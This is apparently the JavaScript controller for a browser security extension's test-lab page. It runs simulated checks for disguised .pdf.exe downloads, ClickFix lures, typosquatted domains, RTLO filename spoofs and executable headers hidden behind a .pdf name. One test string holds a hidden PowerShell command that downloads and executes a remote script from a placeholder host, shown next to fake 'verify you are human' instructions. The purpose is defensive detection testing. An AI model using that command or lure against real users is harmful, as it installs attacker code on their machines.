/* SafeLink Guardian v2 — Safe Interactive Test Lab Controller */
(function () {
  'use strict';

  const outputPanel = document.getElementById('outputPanel');
  const outputTitle = document.getElementById('outputTitle');
  const outputBadge = document.getElementById('outputBadge');
  const outputBody = document.getElementById('outputBody');

  let threatList = null;
  let trustedData = null;

  function escapeHtml(str) {
    return String(str || '').replace(/[&<>"']/g, (ch) => ({
      '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
    }[ch]));
  }

  function showResult(title, res, extraNote) {
    const sev = res.severity || 'safe';
    outputPanel.className = `output-panel sev-${sev}`;
    outputTitle.textContent = title;
    outputBadge.className = `badge badge-${sev}`;
    outputBadge.textContent = `${res.severityLabel || sev} · ${res.score}/100`;

    const reasons = Array.isArray(res.reasons) ? res.reasons : [];
    const listHtml = reasons.length
      ? reasons.map((r) => `
          <div class="reason-row">
            <div>
              <span class="badge-layer">${escapeHtml(r.layer || 'Local Check')}</span>
              <strong>${escapeHtml(r.title)}</strong>
              <p>${escapeHtml(r.detail)}</p>
            </div>
            <span class="pts">+${Number(r.points) || 0}</span>
          </div>
        `).join('')
      : '<p style="margin:0;font-size:13px;color:#059669;">No suspicious indicators found.</p>';

    outputBody.innerHTML = `${extraNote ? `<p style="margin:0 0 10px;font-size:12.5px;color:#334155;">${escapeHtml(extraNote)}</p>` : ''}${listHtml}`;
    outputPanel.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
  }

  function loadData() {
    return new Promise((resolve) => {
      if (typeof chrome !== 'undefined' && chrome.runtime && chrome.runtime.sendMessage) {
        chrome.runtime.sendMessage({ type: 'GET_CONTENT_CONFIG' }, (res) => {
          if (!chrome.runtime.lastError && res && res.ok) {
            threatList = res.threatList;
            trustedData = res.trustedData;
          }
          resolve();
        });
      } else {
        resolve();
      }
    });
  }

  // Scenario 1: Disguised .pdf.exe pre-launch interception (opens REAL warning page)
  document.getElementById('testDoubleExt').addEventListener('click', () => {
    const item = {
      url: 'https://instant-notes-download.example/download/DBMS_Unit3_Notes.pdf.exe',
      filename: 'DBMS_Unit3_Notes.pdf.exe',
      mime: 'application/x-msdownload',
      fileSize: 482310,
      referrer: 'https://free-pdf-crack.example/dbms-notes'
    };
    if (typeof chrome !== 'undefined' && chrome.runtime && chrome.runtime.sendMessage) {
      chrome.runtime.sendMessage({ type: 'SIMULATE_DOWNLOAD_WARNING', item, openPage: true }, (res) => {
        if (res && res.ok) {
          showResult('Pre-Launch Warning Triggered (Opened in New Tab)', res.warning.analysis, 'Zero dangerous bytes were saved to disk.');
        }
      });
    } else {
      showResult('Disguised .pdf.exe Analysis', SafeLinkAnalyzer.analyzeDownload(item, { threatList, trustedData }));
    }
  });

  // Scenario 2: Anti-ClickFix detection (harmless string — never executes or modifies clipboard!)
  document.getElementById('testClickFix').addEventListener('click', () => {
    const fakePage = 'Verify you are human. To complete verification, press Win + R, then press Ctrl + V, and press Enter to verify.';
    const fakeClipboard = 'powershell.exe -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString(\'https://verify-human-captcha.invalid/fix.ps1\')"';
    const res = SafeLinkAnalyzer.analyzeClickFixText(fakePage, fakeClipboard);
    showResult('Layer 2 — Anti-ClickFix Guard Simulation', res, 'Harmless demo text analyzed in memory. Your clipboard was NOT modified and nothing was executed.');
  });

  // Scenario 3: Offline URLhaus threat list match
  document.getElementById('testUrlhaus').addEventListener('click', () => {
    const res = SafeLinkAnalyzer.analyzeUrl('https://free-pdf-crack.example/download/fake-pdf-installer', { threatList, trustedData });
    showResult('Layer 3 — Offline URLhaus Threat Match', res, 'Matched locally from bundled data/threat-lists.json with zero external network requests.');
  });

  // Scenario 4: Typosquatting & homoglyph lookalike
  document.getElementById('testTyposquat').addEventListener('click', () => {
    const r1 = SafeLinkAnalyzer.analyzeUrl('https://npte1-ac-in.free-notes.xyz/login', { threatList, trustedData });
    const r2 = SafeLinkAnalyzer.analyzeUrl('https://g00gle.com/drive', { threatList, trustedData });
    const combinedScore = Math.min(100, r1.score + r2.score);
    const combinedSeverity = SafeLinkAnalyzer.getSeverity(combinedScore);
    const combined = {
      score: combinedScore,
      severity: combinedSeverity,
      severityLabel: SafeLinkAnalyzer.getSeverityLabel(combinedSeverity),
      reasons: [...r1.reasons, ...r2.reasons]
    };
    showResult('Layer 1 — Academic Typosquatting & Homoglyph Check', combined, 'Checked "npte1-ac-in.free-notes.xyz" and "g00gle.com" against protected domains.');
  });

  // Scenario 5: Shortened link
  document.getElementById('testShortener').addEventListener('click', () => {
    const res = SafeLinkAnalyzer.analyzeUrl('https://bit.ly/free-lab-manual-pdf', { threatList, trustedData });
    showResult('Layer 1 — Shortened Link Check', res, 'Shorteners conceal final destinations when forwarded in student groups.');
  });

  // Scenario 6: RTLO spoofed filename
  document.getElementById('testRtlo').addEventListener('click', () => {
    const spoofed = 'DBMS_Report_\u202Efdp.exe';
    const res = SafeLinkAnalyzer.analyzeFilename(spoofed);
    showResult('Layer 1 — Hidden Unicode RTLO Spoof Check', res, 'Detected invisible Unicode Right-to-Left Override character (U+202E) used to disguise extensions.');
  });

  // Scenario 7: Magic-byte mismatch (harmless 8-byte in-memory array starting with MZ)
  document.getElementById('testMagicByte').addEventListener('click', () => {
    const demoBytes = new Uint8Array([0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
    const res = SafeLinkAnalyzer.inspectFileBytes(demoBytes, 'Lecture_Notes.pdf');
    showResult('Layer 1 — Magic-Byte Header Spoof Check', res, `Inspected leading header bytes (${res.headerHex}) in memory — caught Windows PE signature hidden inside a .pdf filename.`);
  });

  // Custom URL / filename tester
  document.getElementById('btnRunCustomUrl').addEventListener('click', () => {
    const val = document.getElementById('customUrl').value.trim();
    if (!val) return;
    const res = val.includes('/') || val.includes(':')
      ? SafeLinkAnalyzer.analyzeUrl(val, { threatList, trustedData })
      : SafeLinkAnalyzer.analyzeFilename(val);
    showResult(`Custom Check: ${val}`, res);
  });

  // Custom ClickFix prompt tester
  document.getElementById('btnRunCustomText').addEventListener('click', () => {
    const val = document.getElementById('customText').value.trim();
    if (!val) return;
    const res = SafeLinkAnalyzer.analyzeClickFixText(val, val);
    showResult('Custom Anti-ClickFix Prompt Check', res);
  });

  loadData();
})();
